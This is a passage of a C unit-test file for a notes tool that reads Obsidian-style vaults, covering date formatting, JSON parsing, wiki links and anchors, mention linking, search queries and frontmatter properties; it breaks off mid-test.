/* Unit tests for the core modules. Build and run: make test */
#include <locale.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <sys/stat.h>
#include <unistd.h>
#include <netinet/in.h>
#include <sys/socket.h>

#include "datefmt.h"
#include "help.h"
#include "attach.h"
#include "nettools.h"
#include "nmapxml.h"
#include "cvss.h"
#include "findings.h"
#include "findtools.h"
#include "meta.h"
#include "xml.h"
#include "evidence.h"
#include "ir.h"
#include "baseline.h"
#include "harden.h"
#include "patches.h"
#include "hosts.h"
#include "inventory.h"
#include "netcalc.h"
#include "mdtable.h"
#include "worklog.h"
#include "json.h"
#include "links.h"
#include "ops.h"
#include "setup.h"
#include "tutorial.h"
#include "props.h"
#include "recur.h"
#include "search.h"
#include "xlsx.h"
#include "dbs.h"
#include "secrets.h"
#include "publish.h"
#include "printout.h"
#include "spell.h"
#include "tasks.h"
#include "course.h"
#include <dirent.h>

static int fails, passes;

#define CHECK(cond, ...) do {                                   \
        if (cond) { passes++; } else {                          \
            fails++; printf("FAIL %s:%d: ", __FILE__, __LINE__); \
            printf(__VA_ARGS__); putchar('\n'); }               \
    } while (0)

static struct tm make_tm(int y, int mo, int d, int h, int mi, int s)
{
    struct tm tm;
    memset(&tm, 0, sizeof tm);
    tm.tm_year = y - 1900;
    tm.tm_mon = mo - 1;
    tm.tm_mday = d;
    tm.tm_hour = h;
    tm.tm_min = mi;
    tm.tm_sec = s;
    tm.tm_isdst = -1;
    mktime(&tm);            /* fills in tm_wday and tm_yday */
    return tm;
}

static void date_is(const struct tm *tm, const char *fmt, const char *want)
{
    char *got = datefmt_str(fmt, tm);
    CHECK(strcmp(got, want) == 0, "datefmt(\"%s\") = \"%s\", want \"%s\"", fmt, got, want);
    free(got);
}

static void test_datefmt(void)
{
    struct tm a = make_tm(2026, 12, 31, 9, 5, 7);   /* Thursday */
    date_is(&a, "YYYY-MM-DD", "2026-12-31");
    date_is(&a, "dddd, MMMM Do YYYY", "Thursday, December 31st 2026");
    date_is(&a, "ddd MMM D YY", "Thu Dec 31 26");
    date_is(&a, "dd d", "Th 4");
    date_is(&a, "h:mm A", "9:05 AM");
    date_is(&a, "HH:mm:ss", "09:05:07");
    date_is(&a, "hh a", "09 am");
    date_is(&a, "DDDD DDD Q", "365 365 4");
    date_is(&a, "[Week] ww gggg", "Week 01 2027");      /* locale week of Jan 1 */
    date_is(&a, "[W]W GGGG", "W53 2026");               /* ISO 8601 */
    date_is(&a, "YYYY/MM-MMMM/YYYY-MM-DD", "2026/12-December/2026-12-31");
    date_is(&a, "[Today is] dddd", "Today is Thursday");
    date_is(&a, "[unclosed", "[unclo7e4");    /* as moment.js: s, d are tokens */

    struct tm b = make_tm(2027, 1, 3, 15, 0, 0);    /* Sunday */
    date_is(&b, "ww gggg W GGGG", "02 2027 53 2026");
    date_is(&b, "h A", "3 PM");
    date_is(&b, "M/D/YY", "1/3/27");

    struct tm c = make_tm(2026, 3, 1, 0, 0, 0);
    date_is(&c, "Do", "1st");
    date_is(&c, "h a", "12 am");
    struct tm d = make_tm(2026, 3, 11, 12, 0, 0);
    date_is(&d, "Do h A", "11th 12 PM");
    struct tm e = make_tm(2026, 3, 22, 0, 0, 0);
    date_is(&e, "Do", "22nd");
    struct tm f = make_tm(2026, 3, 23, 0, 0, 0);
    date_is(&f, "Do", "23rd");
    struct tm g = make_tm(2026, 1, 1, 0, 0, 0);     /* Thursday: week 1 */
    date_is(&g, "w ww DDDD", "1 01 001");
}

static void json_is(const char *doc, const char *key, int rc, const char *want)
{
    char out[64];
    int got = json_get_string(doc, key, out, sizeof out);
    CHECK(got == rc, "json_get_string(%s) rc %d, want %d", key, got, rc);
    if (rc == 1)
        CHECK(strcmp(out, want) == 0, "json %s = \"%s\", want \"%s\"", key, out, want);
}

static void test_json(void)
{
    const char *doc =
        "\xEF\xBB\xBF {\n"
        "  \"nested\": {\"folder\": \"wrong\", \"a\": [1, 2.5e3, {\"x\": \"y\"}, null]},\n"
        "  \"flag\": true, \"n\": -12,\n"
        "  \"folder\": \"Journal/Daily/\",\n"
        "  \"esc\": \"a\\\"b\\\\c\\/d\\n\",\n"
        "  \"uni\": \"caf\\u00e9 \\ud83d\\ude00\",\n"
        "  \"lone\": \"\\ud83d!\",\n"
        "  \"empty\": \"\"\n"
        "}";
    json_is(doc, "folder", 1, "Journal/Daily/");       /* not the nested one */
    json_is(doc, "esc", 1, "a\"b\\c/d\n");
    json_is(doc, "uni", 1, "caf\xC3\xA9 \xF0\x9F\x98\x80");
    json_is(doc, "lone", 1, "\xEF\xBF\xBD!");
    json_is(doc, "empty", 1, "");
    json_is(doc, "flag", 0, NULL);                     /* not a string */
    json_is(doc, "missing", 0, NULL);
    json_is("{}", "x", 0, NULL);
    json_is("[1]", "x", -1, NULL);
    json_is("{\"a\": }", "x", -1, NULL);
    json_is("{\"a\": \"unterminated", "a", -1, NULL);
    json_is("{\"a\": \"bad \\q\"}", "a", -1, NULL);
    json_is("{\"a\": \"\\u12\"}", "a", -1, NULL);

    char small[6];                       /* "caf" + 'é' (2 bytes) + NUL = 6 */
    json_get_string("{\"k\":\"caf\xC3\xA9s\"}", "k", small, sizeof small);
    CHECK(strcmp(small, "caf\xC3\xA9") == 0, "truncation kept whole chars: %s", small);
    char tiny[5];                        /* must not split the 2-byte 'é' */
    json_get_string("{\"k\":\"caf\xC3\xA9s\"}", "k", tiny, sizeof tiny);
    CHECK(strcmp(tiny, "caf") == 0, "truncation at boundary: %s", tiny);

    char deep[400] = "{\"a\":";
    for (int i = 0; i < 80; i++)
        strcat(deep, "[");
    CHECK(json_get_string(deep, "z", small, sizeof small) == -1, "deep nesting rejected");
}

static void links_are(const char *text, const char *want)
{
    StrVec v = {0};
    links_parse(text, &v);
    char got[512] = "";
    for (size_t i = 0; i < v.len; i++) {
        if (i)
            strcat(got, ",");
        strcat(got, v.items[i]);
    }
    CHECK(strcmp(got, want) == 0, "links_parse: got \"%s\", want \"%s\"", got, want);
    sv_free(&v);
}

static void test_links(void)
{
    links_are("[[A]] [[b|alias]] [[C#Head]] [[d/E.md]] [[ ]] [[unclosed", "A,b,C,d/E");
    links_are("[[A]] and [[a]] dup", "A");
    links_are("`[[code]]` [[real]]", "real");
    links_are("``a ` [[in double]]`` [[after]]", "after");
    links_are("` unclosed [[seen]]", "seen");
    links_are("```\n[[fenced]]\n```\n[[out]]", "out");
    links_are("~~~md\n[[tilde]]\n```\n[[still in]]\n~~~\n[[out]]", "out");
    links_are("````\n```\n[[inner]]\n````\n[[out]]", "out");
    links_are("    ```\n[[indented 4 is not a fence]]", "indented 4 is not a fence");
    links_are("![[embed.png]] [[./rel]] [[/abs]]", "embed.png,./rel,abs");
    links_are("[[a\nb]] [[ok]]", "ok");
    links_are("| [[Table Note\\|alias]] | [[img.png\\|200]] |", "Table Note,img.png");
    links_are("[[a\\b]]", "a\\b");          /* a backslash elsewhere stays */

    CHECK(links_is_attachment_name("img/Photo.PNG"), "png is an attachment");
    CHECK(links_is_attachment_name("a.canvas"), "canvas is an attachment");
    CHECK(!links_is_attachment_name("v1.2"), "v1.2 is a note name");
    CHECK(!links_is_attachment_name(".png"), "dotfile is not");
    CHECK(!links_is_attachment_name("Meeting 11.27"), "dated note is not");
}

/* section [lo, hi) of anchor in text, as a string; "-" if not found */
static void anchor_is(const char *text, const char *anchor, const char *want_at,
                      const char *want_section)
{
    size_t at, lo, hi;
    int rc = links_find_anchor(text, 0, anchor, &at, &lo, &hi);
    if (!want_at) {
        CHECK(rc != 0, "anchor '%s' should not be found", anchor);
        return;
    }
    if (rc != 0) {
        CHECK(0, "anchor '%s' not found", anchor);
        return;
    }
    CHECK(strncmp(text + at, want_at, strlen(want_at)) == 0, "anchor '%s' at '%.20s'",
          anchor, text + at);
    char got[512];
    snprintf(got, sizeof got, "%.*s", (int)(hi - lo), text + lo);
    CHECK(strcmp(got, want_section) == 0, "anchor '%s' section '%s', want '%s'",
          anchor, got, want_section);
}

static void write_note(const char *dir, const char *name, const char *text)
{
    char p[512];
    snprintf(p, sizeof p, "%s/%s.md", dir, name);
    FILE *f = fopen(p, "w");
    fputs(text, f);
    fclose(f);
}

static void test_anchors(void)
{
    struct { const char *in, *want; } an[] = {
        { "Note#Plan", "Plan" }, { "Note#^q1|see", "^q1" }, { "#Plan", "Plan" },
        { "Note", NULL }, { "Note|a#b", NULL }, { "Note# ", NULL },
        { "Note#H\\|alias", "H" }, { "Note#Top#Sub", "Top#Sub" },
    };
    for (size_t i = 0; i < sizeof an / sizeof an[0]; i++) {
        char *a = links_anchor(an[i].in, strlen(an[i].in));
        CHECK(an[i].want ? a && strcmp(a, an[i].want) == 0 : a == NULL,
              "links_anchor(%s) = %s", an[i].in, a ? a : "NULL");
        free(a);
    }

    const char *doc =
        "# Top\nintro\n\n## Plan: Q1\nstep one\n### Detail\nmore\n"
        "```\n## Not a heading\n```\n## Next ##\nlast para line one\nline two ^p2\n\n"
        "- item a ^ia\n- item b\n\n| t | t |\n^tbl\n";
    anchor_is(doc, "Plan: Q1", "## Plan: Q1",
              "## Plan: Q1\nstep one\n### Detail\nmore\n```\n## Not a heading\n```\n");
    anchor_is(doc, "plan q1", "## Plan: Q1", "## Plan: Q1\nstep one\n### Detail\nmore\n"
              "```\n## Not a heading\n```\n");                      /* case, ':' ignored */
    anchor_is(doc, "Top#Plan Q1", "## Plan", "## Plan: Q1\nstep one\n### Detail\nmore\n"
              "```\n## Not a heading\n```\n");                      /* last part counts */
    anchor_is(doc, "Detail", "### Detail", "### Detail\nmore\n```\n## Not a heading\n```\n");
    anchor_is(doc, "Not a heading", NULL, NULL);                    /* inside a fence */
    anchor_is(doc, "Next", "## Next ##", "## Next ##\nlast para line one\nline two ^p2\n\n"
              "- item a ^ia\n- item b\n\n| t | t |\n^tbl\n");       /* closing #s dropped */
    anchor_is(doc, "^p2", "line two", "last para line one\nline two ^p2\n");
    anchor_is(doc, "^ia", "- item a", "- item a ^ia\n");
    anchor_is(doc, "^tbl", "^tbl", "| t | t |\n");
    anchor_is(doc, "^nope", NULL, NULL);
    anchor_is(doc, "Missing", NULL, NULL);
    anchor_is("text^x\n", "^x", NULL, NULL);                        /* needs a space before */

    /* embeds, through a real vault */
    char dir[] = "/tmp/cnotes-unit-XXXXXX";
    if (!mkdtemp(dir)) {
        CHECK(0, "mkdtemp");
        return;
    }
    write_note(dir, "Plan", "# Plan\nintro\n\n## Budget\nless\n\n## Later\nmaybe\n");
    write_note(dir, "Home", "top\n![[Plan#Budget]]\n```\n![[Plan]]\n```\n![[Loop]]\n"
                            "![[Plan#Gone]]\n![[pic.png]]\nend\n");
    write_note(dir, "Loop", "loop\n![[Home]]\n");
    Vault v;
    CHECK(vault_load(&v, dir) == 0, "vault loads");
    long home = vault_resolve(&v, "Home");
    Buf out = {0};
    IdxVec map = {0};
    links_expand(&v, (size_t)home, &out, &map);
    const char *want =
        "top\n![[Plan#Budget]]\n\x01## Budget\n\x01less\n```\n![[Plan]]\n```\n![[Loop]]\n"
        "\x01loop\n\x01![[Home]]\n\x01\x01(Home is already shown here)\n"
        "![[Plan#Gone]]\n\x01(no heading 'Gone' in Plan)\n![[pic.png]]\n"
        "\x01(no file called 'pic.png')\nend\n";
    CHECK(strcmp(out.s, want) == 0, "links_expand:\n%s", out.s);
    const char *end = strstr(v.notes[home].text, "end");
    CHECK(strcmp(out.s + links_map_offset(&map, (size_t)(end - v.notes[home].text)), "end\n") == 0,
          "offset map lands on 'end'");
    const Note *hn = &v.notes[home];
    CHECK(hn->nrefs == 4 && hn->refs[0].embed && hn->refs[0].anchor &&
          strcmp(hn->refs[0].anchor, "Budget") == 0, "refs keep anchors and embeds (%zu)",
          hn->nrefs);
    buf_free(&out);
    iv_free(&map);
    vault_free(&v);
    const char *names[] = { "Plan", "Home", "Loop" };
    for (int i = 0; i < 3; i++) {
        char p[512];
        snprintf(p, sizeof p, "%s/%s.md", dir, names[i]);
        unlink(p);
    }
    rmdir(dir);
}

static char *slurp(const char *dir, const char *name)
{
    char p[512];
    snprintf(p, sizeof p, "%s/%s.md", dir, name);
    return read_file(p);
}

static void test_mentions(void)
{
    char dir[] = "/tmp/cnotes-unit-XXXXXX";
    if (!mkdtemp(dir)) {
        CHECK(0, "mkdtemp");
        return;
    }
    write_note(dir, "Plan", "---\naliases: [Big Plan]\n---\n# Plan\nthe plan itself\n");
    write_note(dir, "Notes",
               "---\nsummary: Plan\n---\n"
               "The plan. [[Plan]] `Plan` #plan Plans planning airplane PLAN!\n"
               "The Big Plan [Plan](Plan.md) http://x/Plan\n"
               "```\nPlan\n```\n"
               "| a | Big Plan |\n"
               "caf\xC3\xA9 Plan\xC3\xA9 \xC3\xA9Plan (Plan)\n");
    Vault v;
    vault_load(&v, dir);
    long plan = vault_resolve(&v, "Plan"), notes = vault_resolve(&v, "Notes");
    MentionVec mv = {0};
    links_mentions(&v, (size_t)plan, &mv);
    const char *want[] = { "plan", "PLAN", "Big Plan", "Big Plan", "Plan" };
    size_t lines[] = { 4, 4, 5, 9, 10 };
    CHECK(mv.len == 5, "5 mentions, got %zu", mv.len);
    for (size_t k = 0; k < mv.len && k < 5; k++) {
        const Mention *m = &mv.items[k];
        CHECK(m->note == (size_t)notes && m->len == strlen(want[k]) &&
              strncmp(v.notes[notes].text + m->off, want[k], m->len) == 0 && m->line == lines[k],
              "mention %zu: '%.*s' line %zu", k, (int)m->len, v.notes[notes].text + m->off, m->line);
    }

    /* linking: the words are kept; an alias needs the title; a table needs \| */
    char err[300];
    int rc = ops_link_mention(&v, &mv.items[3], (size_t)plan, 0, err, sizeof err);
    char *after = slurp(dir, "Notes");
    CHECK(rc == 0 && strstr(after, "| a | [[Plan\\|Big Plan]] |"), "table mention linked: %s", after);
    free(after);
    vault_free(&v);
    mentions_free(&mv);

    vault_load(&v, dir);
    links_mentions(&v, (size_t)vault_resolve(&v, "Plan"), &mv);
    CHECK(mv.len == 4, "one fewer mention after linking (%zu)", mv.len);
    rc = ops_link_mention(&v, &mv.items[0], (size_t)vault_resolve(&v, "Plan"), 0, err, sizeof err);
    after = slurp(dir, "Notes");
    CHECK(rc == 0 && strstr(after, "The [[plan]]. [[Plan]]"), "own words kept: %s", after);
    free(after);
    write_note(dir, "Notes", "changed on disk\n");
    rc = ops_link_mention(&v, &mv.items[2], (size_t)vault_resolve(&v, "Plan"), 0, err, sizeof err);
    CHECK(rc != 0 && strstr(err, "changed since"), "refuses when the file changed: %s", err);
    mentions_free(&mv);
    vault_free(&v);

    vault_load(&v, dir);
    links_mentions(&v, (size_t)vault_resolve(&v, "Plan"), &mv);
    long nt = vault_resolve(&v, "Notes");
    /* alias outside a table */
    write_note(dir, "Notes", "see the Big Plan\n");
    vault_free(&v);
    mentions_free(&mv);
    vault_load(&v, dir);
    links_mentions(&v, (size_t)vault_resolve(&v, "Plan"), &mv);
    CHECK(mv.len == 1, "alias mention (%zu)", mv.len);
    if (mv.len)
        ops_link_mention(&v, &mv.items[0], (size_t)vault_resolve(&v, "Plan"), 0, err, sizeof err);
    after = slurp(dir, "Notes");
    CHECK(strcmp(after, "see the [[Plan|Big Plan]]\n") == 0, "alias linked via title: %s", after);
    free(after);
    (void)nt;
    mentions_free(&mv);
    vault_free(&v);
    const char *names[] = { "Plan", "Notes" };
    for (int i = 0; i < 2; i++) {
        char p[512];
        snprintf(p, sizeof p, "%s/%s.md", dir, names[i]);
        unlink(p);
    }
    rmdir(dir);
}

/* names of the notes a query finds, space-separated, in vault order */
static void query_is(const Vault *v, const char *q, const char *want)
{
    IdxVec r = {0};
    search_notes(v, q, &r);
    char got[512] = "";
    for (size_t k = 0; k < r.len; k++) {
        if (k)
            strcat(got, " ");
        strncat(got, v->notes[r.items[k]].title, 100);
    }
    CHECK(strcmp(got, want) == 0, "query [%s] -> '%s', want '%s'", q, got, want);
    iv_free(&r);
}

static void test_queries(void)
{
    char dir[] = "/tmp/cnotes-unit-XXXXXX", sub[600];
    if (!mkdtemp(dir)) {
        CHECK(0, "mkdtemp");
        return;
    }
    snprintf(sub, sizeof sub, "%s/projects", dir);
    mkdir(sub, 0700);
    write_note(sub, "Budget", "The budget review is Friday.\n- [ ] email Sam about budget\n"
                              "- [x] call bank\n#work\n");
    write_note(dir, "Review", "review of the draft\nbudget comes later\n1. [ ] call Ann\n");
    write_note(dir, "Old", "---\naliases: [Ancient]\n---\nbudget review 2020 draft\n#work/old\n");
    Vault v;
    vault_load(&v, dir);
    query_is(&v, "", "Budget Old Review");
    query_is(&v, "budget review", "Budget Old Review");         /* both words */
    query_is(&v, "review budget", "Budget Old Review");         /* any order */
    query_is(&v, "\"budget review\"", "Budget Old");            /* phrase */
    query_is(&v, "BUDGET -draft", "Budget");
    query_is(&v, "draft OR friday", "Budget Old Review");
    query_is(&v, "friday OR (draft -2020)", "Budget Review");
    query_is(&v, "draft or friday", "");                        /* lowercase or is a word */
    query_is(&v, "path:projects", "Budget");
    query_is(&v, "file:rev", "Review");
    query_is(&v, "file:(re view)", "Review");
    query_is(&v, "-path:projects", "Old Review");
    query_is(&v, "#work", "Budget Old");
    query_is(&v, "tag:work/old", "Old");
    query_is(&v, "tag:#WORK", "Budget Old");
    query_is(&v, "ancient", "Old");                             /* alias */
    query_is(&v, "content:ancient", "Old");     /* frontmatter is text, as in Obsidian */
    query_is(&v, "content:rev -content:draft", "Budget");
    query_is(&v, "line:(budget review)", "Budget Old");
    query_is(&v, "line:(budget later)", "Review");
    query_is(&v, "line:(budget friday later)", "");
    query_is(&v, "task-todo:", "Budget Review");
    query_is(&v, "task-todo:call", "Review");                   /* numbered list task */
    query_is(&v, "task-done:call", "Budget");
    query_is(&v, "task:call", "Budget Review");
    query_is(&v, "task:(call OR email) -file:review", "Budget");
    query_is(&v, "task:\"call bank\"", "Budget");
    query_is(&v, "10:30", "");                                  /* not an operator */
    query_is(&v, "[aliases]", "Old");
    query_is(&v, "[ALIASES:anc]", "Old");                       /* names and values ignore case */
    query_is(&v, "[aliases:x OR ancient]", "Old");
    query_is(&v, "[aliases:-ancient]", "");
    query_is(&v, "-[aliases]", "Budget Review");
    query_is(&v, "[aliases:null]", "");
    query_is(&v, "[nope]", "");
    const char *odd[] = { "(((", ")))", "\"", "-", "- -", "OR OR", "line:", "line:(", "file:)",
                          "((a OR) b", "-(", "task-todo:()", "\"\"", "#", "tag:" };
    for (size_t k = 0; k < sizeof odd / sizeof odd[0]; k++) {
        IdxVec r = {0};
        search_notes(&v, odd[k], &r);           /* must not crash or hang */
        iv_free(&r);
    }
    CHECK(1, "odd queries survive");
    StrVec terms = {0};
    size_t n = search_text_terms("budget \"a b\" -draft #work file:x line:(c OR d) task-todo:e", &terms);
    CHECK(n == 5 && terms.len == 5 && strcmp(terms.items[1], "a b") == 0 &&
          strcmp(terms.items[4], "e") == 0, "text terms: %zu", n);
    sv_free(&terms);
    IdxVec h = {0};
    search_hits("a budget, a review; Budget", "review budget", &h);
    CHECK(h.len == 6 && h.items[0] == 2 && h.items[2] == 12 && h.items[4] == 20,
          "hits for both words, in order (%zu)", h.len / 2);
    iv_free(&h);
    search_hits("abcd", "abc bc", &h);
    CHECK(h.len == 2 && h.items[0] == 0 && h.items[1] == 3, "overlapping hits merged");
    iv_free(&h);
    /* Tab completion */
    struct { const char *in; int kind; const char *want; size_t start; } tc[] = {
        { "#wo", SEARCH_COMPLETE_QUERY, "#work |#work/old ", 0 },
        { "budget -#work/o", SEARCH_COMPLETE_QUERY, "#work/old ", 8 },
        { "x tag:WORK/", SEARCH_COMPLETE_QUERY, "tag:work/old ", 2 },
        { "(a OR path:pro", SEARCH_COMPLETE_QUERY, "path:projects/", 6 },
        { "file:rev", SEARCH_COMPLETE_QUERY, "file:Review ", 0 },
        { "task-", SEARCH_COMPLETE_QUERY, "task-done:|task-todo:", 0 },
        { "ta", SEARCH_COMPLETE_QUERY, "tag:|task-done:|task-todo:|task:", 0 },
        { "budget", SEARCH_COMPLETE_QUERY, "", 0 },
        { "", SEARCH_COMPLETE_QUERY, "", 0 },
        { "pro", SEARCH_COMPLETE_FOLDER, "projects/", 0 },
        { "", SEARCH_COMPLETE_FOLDER, "projects/", 0 },
        { "x/", SEARCH_COMPLETE_FOLDER, "", 0 },
        { "bud", SEARCH_COMPLETE_NOTE, "projects/Budget", 0 },  /* by its title */
        { "pro", SEARCH_COMPLETE_NOTE, "projects/|projects/Budget", 0 },
        { "REV", SEARCH_COMPLETE_NOTE, "Review", 0 },
        { "zz", SEARCH_COMPLETE_NOTE, "", 0 },
        { "[al", SEARCH_COMPLETE_QUERY, "[aliases:", 0 },
        { "budget [aliases:a", SEARCH_COMPLETE_QUERY, "[aliases:Ancient] ", 7 },
    };
    for (size_t k = 0; k < sizeof tc / sizeof tc[0]; k++) {
        StrVec c = {0};
        size_t st = 99;
        search_complete(&v, tc[k].in, tc[k].kind, &c, &st);
        char got[300] = "";
        for (size_t j = 0; j < c.len; j++) {
            if (j)
                strcat(got, "|");
            strncat(got, c.items[j], 60);
        }
        CHECK(strcmp(got, tc[k].want) == 0 && (!c.len || st == tc[k].start),
              "complete [%s] -> '%s' at %zu, want '%s' at %zu", tc[k].in, got, st, tc[k].want, tc[k].start);
        sv_free(&c);
    }
    StrVec pv = {0};
    sv_push(&pv, xstrdup("#Work/a"));
    sv_push(&pv, xstrdup("#work/b"));
    CHECK(search_common_prefix(&pv) == 6, "common prefix ignores case");
    sv_free(&pv);
    vault_free(&v);
    char p[700];
    snprintf(p, sizeof p, "%s/Budget.md", sub); unlink(p);
    snprintf(p, sizeof p, "%s/Review.md", dir); unlink(p);
    snprintf(p, sizeof p, "%s/Old.md", dir); unlink(p);
    rmdir(sub);
    rmdir(dir);
}

/* "name=kind:v1|v2" for each property, joined with "; " */
static void props_are(const char *yaml, const char *want)
{
    PropVec pv = {0};
    props_parse(yaml, yaml + strlen(yaml), 2, &pv);
    char got[1000] = "";
    for (size_t k = 0; k < pv.len; k++) {
        const Property *p = &pv.items[k];
        size_t n = strlen(got);
        snprintf(got + n, sizeof got - n, "%s%s=%s:", k ? "; " : "", p->name, props_kind_name(p->kind));
        for (size_t j = 0; j < p->values.len; j++) {
            n = strlen(got);
            snprintf(got + n, sizeof got - n, "%s%s", j ? "|" : "", p->values.items[j]);
        }
    }
    CHECK(strcmp(got, want) == 0, "props:\n  got  %s\n  want %s", got, want);
    props_free(&pv);
}

static void test_props(void)
{
    props_are("title: A New Hope   # a comment\nyear: 1977\npie: -3.14\nfavorite: true\nreply: false\n",
              "title=text:A New Hope; year=number:1977; pie=number:-3.14; favorite=checkbox:true; "
              "reply=checkbox:false");
    props_are("last:\nnone: null\ntilde: ~\nnext: x\n",
              "last=empty:; none=empty:; tilde=empty:; next=text:x");
    props_are("date: 2020-08-21\ntime: 2020-08-21T10:30:00\nspace: 2020-08-21 10:30\nnotdate: 2020-8-21\n",
              "date=date:2020-08-21; time=datetime:2020-08-21T10:30:00; "
              "space=datetime:2020-08-21 10:30; notdate=text:2020-8-21");
    props_are("q: \"1977\"\ns: 'it''s'\nd: \"say \\\"hi\\\"\"\nhash: \"#not a comment\"\n",
              "q=text:1977; s=text:it's; d=text:say \"hi\"; hash=text:#not a comment");
    props_are("cast:\n  - Mark Hamill\n  - \"Harrison Ford\"\n- Carrie Fisher\n  # a comment\nafter: 1\n",
              "cast=list:Mark Hamill|Harrison Ford|Carrie Fisher; after=number:1");
    props_are("flow: [a, \"b, c\", 'd']\nempty: []\nlinks: [\"[[A]]\", \"[[B|b]]\"]\n",
              "flow=list:a|b, c|d; empty=list:; links=list:[[A]]|[[B|b]]");
    props_are("nested:\n  a: 1\n  b: 2\nmap: {a: 1}\n\"odd key\": v\nurl: https://x.com/a#b\n",
              "nested=other:; map=other:; odd key=text:v; url=text:https://x.com/a#b");
    props_are("lit: |\n  one\n  two\nfold: >\n  one\n  two\nz: 1\n",
              "lit=text:one\ntwo; fold=text:one two; z=number:1");
    props_are("a:1\nb: \r\nc: x\r\n", "b=empty:; c=text:x");          /* a:1 is not a key */
    props_are("{ \"tags\": [\"j\", 2], \"pub\": false, \"n\": 3, \"w\": \"2026-01-02\", \"o\": {}, \"z\": null }",
              "tags=list:j|2; pub=checkbox:false; n=number:3; w=date:2026-01-02; o=other:; z=empty:");
    props_are("{ broken json", "");
    props_are("", "");
    CHECK(props_kind_from_obsidian("multitext") == PROP_LIST && props_kind_from_obsidian("datetime") ==
          PROP_DATETIME && props_kind_from_obsidian("nope") == -1, "types.json names");

    JsonValue j;
    CHECK(json_parse("{\"a\": [1, \"x\\u00e9\", true, null, {\"b\": -2.5e3}]}", &j) == 0 &&
          json_object_get(&j, "a")->len == 5 &&
          strcmp(json_object_get(&j, "a")->items[1].str, "x\xC3\xA9") == 0 &&
          strcmp(json_object_get(&json_object_get(&j, "a")->items[4], "b")->str, "-2.5e3") == 0,
          "json_parse builds the document");
    json_value_free(&j);
    CHECK(json_parse("{\"a\": 1} extra", &j) != 0 && json_parse("[1,", &j) != 0, "json_parse rejects junk");

    /* every escape; a surrogate pair; a lone surrogate becomes U+FFFD */
    CHECK(json_parse("\"\\b\\f\\r\\t\\u0041\\u00C9\\ud83c\\udf89\\ud800x\"", &j) == 0 &&
          j.type == JSON_STRING &&
          !strcmp(j.str, "\b\f\r\tA\xC3\x89\xF0\x9F\x8E\x89\xEF\xBF\xBDx"),
          "json_parse: escapes and surrogates");
    json_value_free(&j);
    CHECK(json_parse("{\"e\": [], \"o\": {}, \"n\": [[], {}]}", &j) == 0 &&
          json_object_get(&j, "e")->type == JSON_ARRAY && json_object_get(&j, "e")->len == 0 &&
          json_object_get(&j, "o")->type == JSON_OBJECT && json_object_get(&j, "n")->len == 2,
          "json_parse: empty arrays and objects");
    json_value_free(&j);
    {
        char deep[200] = "", ok_depth[200] = "";
        for (int k = 0; k < 65; k++) strcat(deep, "[");
        for (int k = 0; k < 65; k++) strcat(deep, "]");
        for (int k = 0; k < 64; k++) strcat(ok_depth, "[");
        for (int k = 0; k < 64; k++) strcat(ok_depth, "]");
        CHECK(json_parse(deep, &j) != 0, "json_parse: nesting deeper than 64 is refused");
        CHECK(json_parse(ok_depth, &j) == 0, "json_parse: 64 deep is fine");
        json_value_free(&j);
    }
    static const char *const junk[] = { "{\"a\" 1}", "{\"a\": 1,}", "\"abc", "\"a\\", "\"\\x\"",
        "\"\\u12\"", "{1: 2}", "[1 2]", "tru", "nul", "-", "\"\x01\"", "", "{\"a\": }" };
    size_t bad_ok = 0;
    for (size_t k = 0; k < sizeof junk / sizeof junk[0]; k++)
        if (json_parse(junk[k], &j) == 0) {
            bad_ok++;
            json_value_free(&j);
        }
    CHECK(bad_ok == 0, "json_parse refuses %zu kinds of malformed input (%zu accepted)",
          sizeof junk / sizeof junk[0], bad_ok);

    /* json_put_str: escapes, valid UTF-8 kept, every invalid byte U+FFFD */
    {
        FILE *f = tmpfile();
        json_put_str(f, "q\"b\\ \x01\t\n\r A\xC3\xA9\xE2\x82\xAC\xF0\x9F\x8E\x89 "
                        "\xC0\xAF|\xED\xA0\x80|\xF4\x90\x80\x80|\xFF");
        rewind(f);
        char got[256] = "";
        size_t n = fread(got, 1, sizeof got - 1, f);
        got[n] = '\0';
        fclose(f);
        const char *want = "\"q\\\"b\\\\ \\u0001\\t\\n\\r A\xC3\xA9\xE2\x82\xAC\xF0\x9F\x8E\x89 "
                           "\xEF\xBF\xBD\xEF\xBF\xBD|\xEF\xBF\xBD\xEF\xBF\xBD\xEF\xBF\xBD|"
                           "\xEF\xBF\xBD\xEF\xBF\xBD\xEF\xBF\xBD\xEF\xBF\xBD|\xEF\xBF\xBD\"";
        CHECK(!strcmp(got, want), "json_put_str: escapes, UTF-8 kept, invalid bytes replaced: %s", got);
    }

    /* through a vault: types.json, tags and aliases, date links */
    char dir[] = "/tmp/cnotes-unit-XXXXXX", p[600];
    if (!mkdtemp(dir)) {
        CHECK(0, "mkdtemp");
        return;
    }
    snprintf(p, sizeof p, "%s/.obsidian", dir);
    mkdir(p, 0700);
    snprintf(p, sizeof p, "%s/.obsidian/types.json", dir);
    FILE *f = fopen(p, "w");
    fputs("{\"types\": {\"year\": \"text\", \"due\": \"date\", \"bad\": 3}}", f);
    fclose(f);
    snprintf(p, sizeof p, "%s/daily", dir);
    mkdir(p, 0700);
    write_note(p, "2026-12-01", "day\n");
    write_note(dir, "A", "---\ntags:\n  - one\n  - \"#Two\"\naliases: x, y\nyear: 1977\n"
                         "due: 2026-12-01\nwhen: 2026-12-02\nat: 2026-12-03T10:00\ntag: old\n---\n");
    write_note(dir, "B", "---\ntags: three four\nyear: 2001\n---\n");
    Vault v;
    vault_load(&v, dir);
    links_add_date_links(&v, "daily", "YYYY-MM-DD");
    long a = vault_resolve(&v, "A"), day = vault_find_rel(&v, "daily/2026-12-01");
    const Note *an = &v.notes[a];
    CHECK(an->tags.len == 2 && strcmp(an->tags.items[1], "two") == 0, "tags from a list");
    CHECK(v.notes[vault_resolve(&v, "B")].tags.len == 2, "tags from text, split on spaces");
    CHECK(an->aliases.len == 2 && strcmp(an->aliases.items[1], "y") == 0, "aliases from text");
    CHECK(vault_prop_type(&v, "YEAR") == PROP_TEXT && vault_prop_type(&v, "bad") == -1 &&
          vault_prop_kind(&v, "when") == PROP_DATE, "property types");
    IdxVec back = {0};
    links_backlinks(&v, (size_t)day, &back);
    CHECK(back.len == 1 && back.items[0] == (size_t)a, "a date property links to its daily note");
    iv_free(&back);
    int have_when = 0, have_at = 0;
    for (size_t k = 0; k < an->links.len; k++) {
        have_when |= strcmp(an->links.items[k], "daily/2026-12-02") == 0;
        have_at |= strcmp(an->links.items[k], "daily/2026-12-03") == 0;
    }
